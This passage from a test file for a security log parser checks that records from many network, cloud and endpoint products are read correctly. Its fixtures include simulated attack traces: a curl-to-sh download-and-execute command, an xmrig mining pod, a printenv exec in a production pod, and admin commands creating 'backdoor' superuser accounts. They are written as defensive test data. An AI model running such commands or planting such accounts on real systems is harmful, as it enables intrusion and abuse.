  ok(/cmd=bash -c curl -s http:\/\/198\.51\.100\.77\/x\.sh \| sh/.test(String(hp.message)), `a hex-encoded auditd argument is decoded into the message  [${String(hp.message).slice(-70)}]`);
  const plain = P('type=EXECVE msg=audit(1782990000.123:4423): argc=2 a0="ls" a1="-la"');
  ok(!/cmd=/.test(String(plain.message)), "an auditd command line already readable is not written twice");
}

// ── Network sensors and the cluster say what the record is about ────────────
// Each of these reached a parser and came out as endpoints only: the agent that
// made the request, how long the session lasted, what kind of file crossed the
// wire, what an exec ran and which image a pod runs were all in the record and
// in no rule's reach.
{
  const zh = P("{\"ts\": 1782990000.123456, \"uid\": \"CHhAvVGS1DHFjwGM9\", \"id.orig_h\": \"10.20.4.14\", \"id.orig_p\": 51234, \"id.resp_h\": \"198.51.100.77\", \"id.resp_p\": 80, \"trans_depth\": 1, \"method\": \"GET\", \"host\": \"shop.corp.example\", \"uri\": \"/admin/config.php\", \"version\": \"1.1\", \"user_agent\": \"python-requests/2.31.0\", \"request_body_len\": 0, \"response_body_len\": 512, \"status_code\": 200, \"status_msg\": \"OK\", \"tags\": []}");
  ok(/^Zeek \[http\]/.test(String(zh.message)) && /ua="python-requests\/2\.31\.0"/.test(String(zh.message)) && /uri=\/admin\/config\.php/.test(String(zh.message)) && !/proto= /.test(String(zh.message)),
    `Zeek http (JSON) carries the request and its user agent  [${String(zh.message).slice(0, 160)}]`);
  const zc = P("{\"ts\": 1782990000.123456, \"uid\": \"CHhAvVGS1DHFjwGM9\", \"id.orig_h\": \"10.20.4.14\", \"id.orig_p\": 51234, \"id.resp_h\": \"198.51.100.77\", \"id.resp_p\": 443, \"proto\": \"tcp\", \"service\": \"ssl\", \"duration\": 86412.551204, \"orig_bytes\": 48213, \"resp_bytes\": 91022, \"conn_state\": \"SF\", \"local_orig\": true, \"local_resp\": false, \"missed_bytes\": 0, \"history\": \"ShADadFf\", \"orig_pkts\": 812, \"orig_ip_bytes\": 90437, \"resp_pkts\": 790, \"resp_ip_bytes\": 132102}");
  ok(/proto=tcp state=SF duration=86412\.551204/.test(String(zc.message)), `Zeek conn (JSON) carries how long the session lasted  [${String(zc.message).slice(0, 160)}]`);
  const zf = P("{\"ts\": 1782990000.123456, \"fuid\": \"Fa1b2c3d4e5\", \"tx_hosts\": [\"198.51.100.77\"], \"rx_hosts\": [\"10.20.4.14\"], \"conn_uids\": [\"CHhAvVGS1DHFjwGM9\"], \"source\": \"HTTP\", \"depth\": 0, \"analyzers\": [\"PE\", \"SHA256\"], \"mime_type\": \"application/x-dosexec\", \"filename\": \"upd.exe\", \"duration\": 0.41, \"is_orig\": false, \"seen_bytes\": 482304, \"total_bytes\": 482304, \"missing_bytes\": 0, \"overflow_bytes\": 0, \"timedout\": false, \"sha256\": \"9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08\"}");
  ok(zf.source === "zeek" && /mime=application\/x-dosexec/.test(String(zf.message)) && zf.sourceIp === "198.51.100.77" && zf.destinationIp === "10.20.4.14" && zf.fields?.fileName === "upd.exe",
    `Zeek files.log is read as Zeek, with the file type, sender and receiver  [${zf.source}/${zf.sourceIp}>${zf.destinationIp}]`);
  const sn = P("07/02-10:00:00.123456  [**] [122:1:1] (portscan) TCP Portscan [**] [Classification: Attempted Information Leak] [Priority: 2] {PROTO:255} 198.51.100.77 -> 10.20.4.7");
  ok(sn.source === "snort" && sn.sourceIp === "198.51.100.77" && sn.destinationIp === "10.20.4.7" && /TCP Portscan/.test(String(sn.message)),
    `a Snort portscan alert ({PROTO:255}) is read as a Snort alert  [${sn.source}/${sn.sourceIp}]`);
  const ke = P("{\"kind\": \"Event\", \"apiVersion\": \"audit.k8s.io/v1\", \"level\": \"Metadata\", \"auditID\": \"c0c9\", \"stage\": \"ResponseStarted\", \"requestURI\": \"/api/v1/namespaces/production/pods/payments-7d9f/exec?command=printenv&container=app&stdout=true\", \"verb\": \"create\", \"user\": {\"username\": \"lchen@corp.example\", \"groups\": [\"system:authenticated\"]}, \"sourceIPs\": [\"10.20.4.14\"], \"userAgent\": \"kubectl/v1.29.2 (linux/amd64)\", \"objectRef\": {\"resource\": \"pods\", \"namespace\": \"production\", \"name\": \"payments-7d9f\", \"apiVersion\": \"v1\", \"subresource\": \"exec\"}, \"responseStatus\": {\"metadata\": {}, \"code\": 101}, \"requestReceivedTimestamp\": \"2026-07-02T10:00:00.123456Z\", \"stageTimestamp\": \"2026-07-02T10:00:00.223456Z\"}");
  ok(/command="printenv"/.test(String(ke.message)), `a k8s exec names the command it ran  [${String(ke.message).slice(-60)}]`);
  const ki = P("{\"kind\": \"Event\", \"apiVersion\": \"audit.k8s.io/v1\", \"level\": \"Request\", \"auditID\": \"c0ca\", \"stage\": \"ResponseComplete\", \"requestURI\": \"/api/v1/namespaces/default/pods\", \"verb\": \"create\", \"user\": {\"username\": \"system:serviceaccount:default:ci\", \"groups\": [\"system:serviceaccounts\"]}, \"sourceIPs\": [\"10.20.4.14\"], \"userAgent\": \"kubectl/v1.29.2 (linux/amd64)\", \"objectRef\": {\"resource\": \"pods\", \"namespace\": \"default\", \"name\": \"worker-x\", \"apiVersion\": \"v1\"}, \"responseStatus\": {\"metadata\": {}, \"code\": 201}, \"requestObject\": {\"kind\": \"Pod\", \"metadata\": {\"name\": \"worker-x\"}, \"spec\": {\"containers\": [{\"name\": \"w\", \"image\": \"docker.io/xmrig/xmrig:6.21.0\", \"args\": [\"-o\", \"pool.example.net:3333\"]}]}}, \"requestReceivedTimestamp\": \"2026-07-02T10:00:00.123456Z\", \"stageTimestamp\": \"2026-07-02T10:00:00.223456Z\"}");
  ok(/image=docker\.io\/xmrig\/xmrig:6\.21\.0/.test(String(ki.message)), `a k8s workload create names its image  [${String(ki.message).slice(-60)}]`);
}

// ── Who signed in to the appliance, and what they changed ───────────────────
// The administration records of five appliance families. Each was either
// stored unparsed, or read with no user, no address and no outcome, or filed
// as a login when it is a configuration change.
{
  const cx = P("<134> 07/02/2026:10:00:03 GMT ns01 0-PPE-0 : default UI CMD_EXECUTED 4824 0 :  User nsroot - Remote_ip 10.20.4.14 - Command \"bind system user backdoor superuser 100\" - Status \"Success\"");
  ok(cx.parserUsed === "citrix-adc" && cx.category === "audit" && cx.action === "config_change" && cx.user === "nsroot" && cx.sourceIp === "10.20.4.14" && /bind system user backdoor superuser/.test(String(cx.message)),
    `a Citrix ADC CMD_EXECUTED record is a configuration change by a named admin  [${cx.parserUsed}/${cx.action}/${cx.user}]`);
  const f5f = P("<85>Jul  2 10:00:01 bigip1 err httpd[4412]: pam_audit: User=baduser tty=(unknown) host=198.51.100.77 failed to login after 1 attempts (start=\"Thu Jul  2 10:00:00 2026\" end=\"Thu Jul  2 10:00:01 2026\").");
  ok(f5f.parserUsed === "f5" && f5f.action === "login_failed" && f5f.user === "baduser" && f5f.sourceIp === "198.51.100.77", `an F5 failed management login names who and from where  [${f5f.parserUsed}/${f5f.action}/${f5f.sourceIp}]`);
  const apmU = P("<141>Jul  2 10:00:02 bigip1 notice apmd[5521]: 01490010:5: /Common/vpn_ap:Common:8f3a2c1d: Username 'mreyes'");
  const apmD = P("<141>Jul  2 10:00:03 bigip1 notice apmd[5521]: 01490102:5: /Common/vpn_ap:Common:8f3a2c1d: Access policy result: Logon_Deny");
  const apmS = P("<141>Jul  2 10:00:01 bigip1 notice apmd[5521]: 01490500:5: /Common/vpn_ap:Common:8f3a2c1d: New session from client IP 198.51.100.77 (ST=B/CC=RO/C=EU) at VIP 10.1.1.5 Listener /Common/vpn_vs (Reputation=Unknown)");
  ok(apmU.user === "mreyes" && apmD.action === "login_failed" && apmS.sourceIp === "198.51.100.77" && apmS.destinationIp === "10.1.1.5"
     && [apmU, apmD, apmS].every((r: any) => r.fields?.sessionId === "8f3a2c1d"),
    `F5 APM lines carry the user, the verdict and the client under one session id  [${apmU.user}/${apmD.action}/${apmS.sourceIp}]`);
  const xrF = P("<132>4412: RP/0/RSP0/CPU0:Jul  2 10:00:00.123 UTC: SSHD_[65811]: %SECURITY-SSHD-4-INFO_FAILURE : Failed authentication attempt by user 'baduser' from '198.51.100.77' on 'vty0'");
  const xrC = P("<134>4413: RP/0/RSP0/CPU0:Jul  2 10:00:01.123 UTC: config[65710]: %MGBL-CONFIG-6-DB_COMMIT : Configuration committed by user 'admin'. Use 'show configuration commit changes 1000000123' to view the changes.");
  ok(xrF.parserUsed === "cisco" && xrF.action === "login_failed" && xrF.user === "baduser" && xrF.sourceIp === "198.51.100.77", `an IOS XR failed login is read  [${xrF.parserUsed}/${xrF.action}/${xrF.user}]`);
  ok(xrC.category === "audit" && xrC.action === "config_change" && xrC.user === "admin", `an IOS XR commit is a configuration change by a named user  [${xrC.category}/${xrC.action}]`);
  const nxF = P("<187>2026 Jul  2 10:00:00 UTC: %AUTHPRIV-3-SYSTEM_MSG: pam_aaa:Authentication failed from 198.51.100.77 - sshd[12345]");
  const nxC = P("<189>n9k-core1: 2026 Jul  2 10:00:01 UTC: %VSHD-5-VSHD_SYSLOG_CONFIG_I: Configured from vty by admin on 10.20.4.14@pts/0");
  const nxA = P("<190>n9k-core1: 2026 Jul  2 10:00:02 UTC: %AAA-6-AAA_ACCOUNTING_MESSAGE: update:10.20.4.14@pts/0:admin:configure terminal ; username backdoor password ******** role network-admin (SUCCESS)");
  const nxL = P("<189>n9k-core1: 2026 Jul  2 10:00:03 UTC: %ETHPORT-5-IF_DOWN_LINK_FAILURE: Interface Ethernet1/12 is down (Link failure)");
  ok(nxF.action === "login_failed" && nxF.sourceIp === "198.51.100.77", `an NX-OS pam_aaa failure is a failed login  [${nxF.action}]`);
  ok(nxC.category === "audit" && nxC.action === "config_change" && nxC.user === "admin" && nxC.sourceIp === "10.20.4.14", `an NX-OS configuration session is a configuration change  [${nxC.category}/${nxC.action}]`);
  ok(nxA.action === "command" && nxA.user === "admin" && /username backdoor/.test(String(nxA.fields?.command)), `an NX-OS accounting record keeps the command  [${nxA.action}/${nxA.user}]`);
  ok(nxL.source === "cisco-ethport" && nxL.category === "network" && !nxL.action, `an ordinary NX-OS line is left to the IOS reader  [${nxL.source}/${nxL.category}]`);
  const ibD = P("<29>Jul  2 10:00:03 infoblox1 httpd: 2026-07-02 10:00:03.123Z [baduser]: Login_Denied - - to=AdminConnector ip=198.51.100.77 info=Local apparently_via=GUI");
  const ibM = P("<29>Jul  2 10:00:05 infoblox1 httpd: 2026-07-02 10:00:05.123Z [admin]: Modified AdminMember backdoor: Changed admin_groups:[\"read-only\"]->[\"admin-group\"]");
  const web = P("<30>Jul  2 10:00:06 web-01 httpd[4412]: [Thu Jul 02 10:00:06.123 2026] [core:notice] [pid 4412]: AH00094: Command line: '/usr/sbin/httpd -D FOREGROUND'");
  ok(ibD.source === "infoblox" && ibD.action === "login_failed" && ibD.user === "baduser" && ibD.sourceIp === "198.51.100.77", `an Infoblox Login_Denied names who and from where  [${ibD.source}/${ibD.action}/${ibD.user}]`);
  ok(ibM.category === "audit" && ibM.action === "modify" && ibM.user === "admin", `an Infoblox object change is an audit record  [${ibM.category}/${ibM.action}]`);
  ok(web.source !== "infoblox", `an Apache httpd line is not taken for Infoblox  [${web.source}]`);
  const jC = P("<189>Jul  2 10:00:01 ex4300 mgd[4412]: UI_COMMIT: User 'admin' requested 'commit' operation (comment: none)");
  const jS = P("<38>Jul  2 10:00:03 ex4300 sshd[4413]: SSHD_LOGIN_FAILED: Login failed for user 'baduser' from host '198.51.100.77'");
  ok(jC.category === "audit" && jC.action === "config_change" && /^UI_COMMIT:/.test(String(jC.message)), `a Junos commit is a configuration change, not a login  [${jC.category}/${jC.action}]`);
  ok(jS.source === "juniper" && jS.action === "login_failed" && jS.user === "baduser" && jS.sourceIp === "198.51.100.77", `a Junos SSHD_LOGIN_FAILED is a failed login  [${jS.source}/${jS.action}]`);
  // …and none of the configuration changes is thrown away as noise.
  for (const [what, l] of [["NX-OS", "<189>n9k-core1: 2026 Jul  2 10:00:01 UTC: %VSHD-5-VSHD_SYSLOG_CONFIG_I: Configured from vty by admin on 10.20.4.14@pts/0"], ["IOS XR", "<134>4413: RP/0/RSP0/CPU0:Jul  2 10:00:01.123 UTC: config[65710]: %MGBL-CONFIG-6-DB_COMMIT : Configuration committed by user 'admin'. Use 'show configuration commit changes 1000000123' to view the changes."], ["Junos", "<189>Jul  2 10:00:01 ex4300 mgd[4412]: UI_COMMIT: User 'admin' requested 'commit' operation (comment: none)"]] as [string, string][]) {
    const g: any = await gateLog(l, "probe-host", "info", "syslog");
    ok(g.action === "store", `the log gate keeps a ${what} configuration change  [${g.action} ${g.reason ?? ""}]`);
  }
  const o = P("{\"CreationTime\": \"2026-07-02T10:00:00\", \"Id\": \"8c2f1b9a-0000-4a3b-9c1d-2e5f6a7b8c9d\", \"Operation\": \"UserLoginFailed\", \"OrganizationId\": \"11111111-2222-3333-4444-555555555555\", \"RecordType\": 15, \"ResultStatus\": \"Failed\", \"UserKey\": \"10032001A2B3C4D5@corp.example\", \"UserType\": 0, \"Version\": 1, \"Workload\": \"AzureActiveDirectory\", \"ClientIP\": \"198.51.100.77\", \"ObjectId\": \"00000002-0000-0ff1-ce00-000000000000\", \"UserId\": \"dpatel@corp.example\", \"AzureActiveDirectoryEventType\": 1, \"ExtendedProperties\": [{\"Name\": \"ResultStatusDetail\", \"Value\": \"UserError\"}, {\"Name\": \"UserAgent\", \"Value\": \"python-requests/2.31.0\"}, {\"Name\": \"RequestType\", \"Value\": \"OAuth2:Token\"}], \"ModifiedProperties\": [], \"Actor\": [{\"ID\": \"dpatel@corp.example\", \"Type\": 5}], \"ActorContextId\": \"11111111-2222-3333-4444-555555555555\", \"ActorIpAddress\": \"198.51.100.77\", \"InterSystemsId\": \"a1\", \"IntraSystemId\": \"b2\", \"Target\": [{\"ID\": \"00000002-0000-0ff1-ce00-000000000000\", \"Type\": 0}], \"TargetContextId\": \"11111111-2222-3333-4444-555555555555\", \"ApplicationId\": \"1b730954-1685-4b74-9bfd-dac224a7b894\", \"ErrorNumber\": \"50126\", \"LogonError\": \"InvalidUserNameOrPassword\"}");
  ok(/error=InvalidUserNameOrPassword/.test(String(o.message)) && /ua="python-requests\/2\.31\.0"/.test(String(o.message)), `an Office 365 failed sign-in says why it failed and what client made it  [${String(o.message).slice(0, 110)}]`);
}

// ── A sign-in to the management plane is a sign-in ──────────────────────────
// Each of these is a product's own record of someone signing in to it, or of an
// administrator changing it. They were read as traffic verdicts ("allow",
// "block", "Accept"), without the account, or at debug level.
{
  const ivF = P("<134>Jul  2 10:00:00 ics01 PulseSecure: 2026-07-02 10:00:00 - ics - [198.51.100.77] baduser(Users)[] - Login failed using auth server AD (Active Directory).  Reason: Failed");
  const ivO = P("<134>Jul  2 10:00:01 ics01 PulseSecure: 2026-07-02 10:00:01 - ics - [198.51.100.77] mreyes(Users)[Staff] - Login succeeded for mreyes/Users (session:00000000) from 198.51.100.77 with Mozilla/5.0 (Windows NT 10.0; Win64; x64).");
  ok(ivF.action === "login_failed" && ivF.user === "baduser" && ivO.action === "login", `Ivanti Connect Secure logins are logins, not allow/deny  [${ivF.action}/${ivO.action}]`);
  const ise = P("<181>Jul  2 10:00:02 ise01 CISE_Administrative_and_Operational_Audit 0000012347 1 0 2026-07-02 10:00:02.123 +00:00 0000098767 51021 NOTICE Administrator-Login: Administrator authentication failed, ConfigVersionId=120, AdminInterface=GUI, AdminIPAddress=198.51.100.77, AdminName=baduser, OperationMessageText=Administrator authentication failed");
  ok(ise.action === "login_failed" && ise.user === "baduser" && ise.sourceIp === "198.51.100.77", `a Cisco ISE failed administrator login names the admin and the client  [${ise.action}/${ise.user}/${ise.sourceIp}]`);
  const cpA = P("<134>1 2026-07-02T10:00:00Z cp-mgmt CheckPoint 4412 - [action:\"Accept\"; flags:\"131072\"; ifdir:\"outbound\"; loguid:\"{0x1,0x2,0x3,0x4}\"; origin:\"10.1.1.70\"; originsicname:\"cn=cp_mgmt,o=cp-mgmt..abc\"; sequencenum:\"1\"; time:\"1782990000\"; version:\"5\"; administrator:\"admin\"; client_ip:\"10.20.4.14\"; operation:\"Create Object\"; objectname:\"backdoor\"; objecttype:\"administrator\"; product:\"SmartConsole\"; sendtotrackerasadvancedauditlog:\"0\"; session_name:\"admin@02/07/2026\"; subject:\"Object Manipulation\"]");
  const cpL = P("<134>1 2026-07-02T10:00:01Z cp-mgmt CheckPoint 4412 - [action:\"Reject\"; flags:\"131072\"; loguid:\"{0x1,0x2,0x3,0x5}\"; origin:\"10.1.1.70\"; sequencenum:\"2\"; time:\"1782990001\"; version:\"5\"; administrator:\"baduser\"; client_ip:\"198.51.100.77\"; operation:\"Log In\"; product:\"SmartConsole\"; reason:\"Wrong user name or password\"; subject:\"Administrator Login\"; operation_number:\"10\"]");
  ok(cpA.category === "audit" && cpA.user === "admin" && cpA.sourceIp === "10.20.4.14" && /Create Object administrator "backdoor" by admin/.test(String(cpA.message)),
    `a Check Point audit record says who did what to which object  [${cpA.category}/${cpA.user}: ${String(cpA.message).slice(0, 70)}]`);
  ok(cpL.category === "authentication" && cpL.action === "login_failed" && cpL.user === "baduser", `a rejected SmartConsole login is a failed login  [${cpL.category}/${cpL.action}/${cpL.user}]`);
  const vc = P("<14>2026-07-02T10:00:03.123Z vcsa01.corp.example vpxd 4412 - - Event [8123456] [1-1] [2026-07-02T10:00:03.100Z] [vim.event.BadUsernameSessionEvent] [error] [baduser] [] [8123456] [Cannot login baduser@198.51.100.77]");
  ok(vc.action === "login_failed" && vc.user === "baduser", `a vCenter BadUsernameSessionEvent is a failed login  [${vc.action}]`);
  const xgA = P("<30>device=\"SFW\" date=2026-07-02 time=10:00:01 timezone=\"UTC\" device_name=\"XG210\" device_id=C22001234ABCDEF log_id=062009617507 log_type=\"Event\" log_component=\"GUI\" log_subtype=\"Admin\" status=\"Failed\" priority=Notice user_name=\"baduser\" src_ip=198.51.100.77 message=\"User baduser failed to login to Web Admin Console because of wrong credentials\"");
  const xgF = P("<30>device=\"SFW\" date=2026-07-02 time=10:00:00 timezone=\"UTC\" device_name=\"XG210\" device_id=C22001234ABCDEF log_id=010102600002 log_type=\"Firewall\" log_component=\"Firewall Rule\" log_subtype=\"Denied\" status=\"Deny\" priority=Information duration=0 fw_rule_id=5 policy_type=1 user_name=\"\" user_gp=\"\" iap=0 application=\"\" in_interface=\"Port2\" out_interface=\"\" src_mac=00:11:22:33:44:55 src_ip=198.51.100.77 src_country_code=ROU dst_ip=10.1.1.5 dst_country_code=R1 protocol=\"TCP\" src_port=51234 dst_port=3389 sent_pkts=0 recv_pkts=0 sent_bytes=0 recv_bytes=0");
  ok(xgA.category === "authentication" && xgA.action === "login_failed" && xgA.level === "warn" && xgA.user === "baduser", `a Sophos failed admin login is not an allowed firewall event  [${xgA.category}/${xgA.action}/${xgA.level}]`);
  ok(xgF.category === "firewall" && xgF.destinationIp === "10.1.1.5", `…and a Sophos firewall deny is still a firewall record  [${xgF.category}/${xgF.action}]`);
  const s1 = P("<14>2026-07-02 10:00:00 s1mgmt CEF:0|SentinelOne|Mgmt|S-25.1|19|New active threat - machine FIN-WS-014|1|rt=2026-07-02 10:00:00.123456 uuid=1234567890123456789 fileHash=9f86d081884c7d659a2feaa0c55ad015a3bf4f1b fileName=invoice.exe filePath=\\\\Device\\\\HarddiskVolume3\\\\Users\\\\mreyes\\\\Downloads\\\\invoice.exe suser=mreyes cat=SystemEvent activityID=1234567890 activityType=19 accountId=111 accountName=Corp siteName=HQ notificationScope=SITE");
  ok(s1.category === "malware" && s1.level === "error" && s1.hostname === "FIN-WS-014" && /file=invoice\.exe/.test(String(s1.message)), `a SentinelOne "New active threat" is a malware detection at error level  [${s1.category}/${s1.level}/${s1.hostname}]`);
  const tac = P("<29>Jul  2 10:00:00 tac01 tac_plus[4412]: login failure: baduser 198.51.100.77 (198.51.100.77) tty1");
  ok(tac.action === "login_failed" && tac.user === "baduser" && tac.sourceIp === "198.51.100.77", `a tac_plus login failure names who and from where  [${tac.action}/${tac.user}]`);
}

console.log(`\n  vendor-records-are-read-in-the-form-the-vendor-sends: ${passed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);
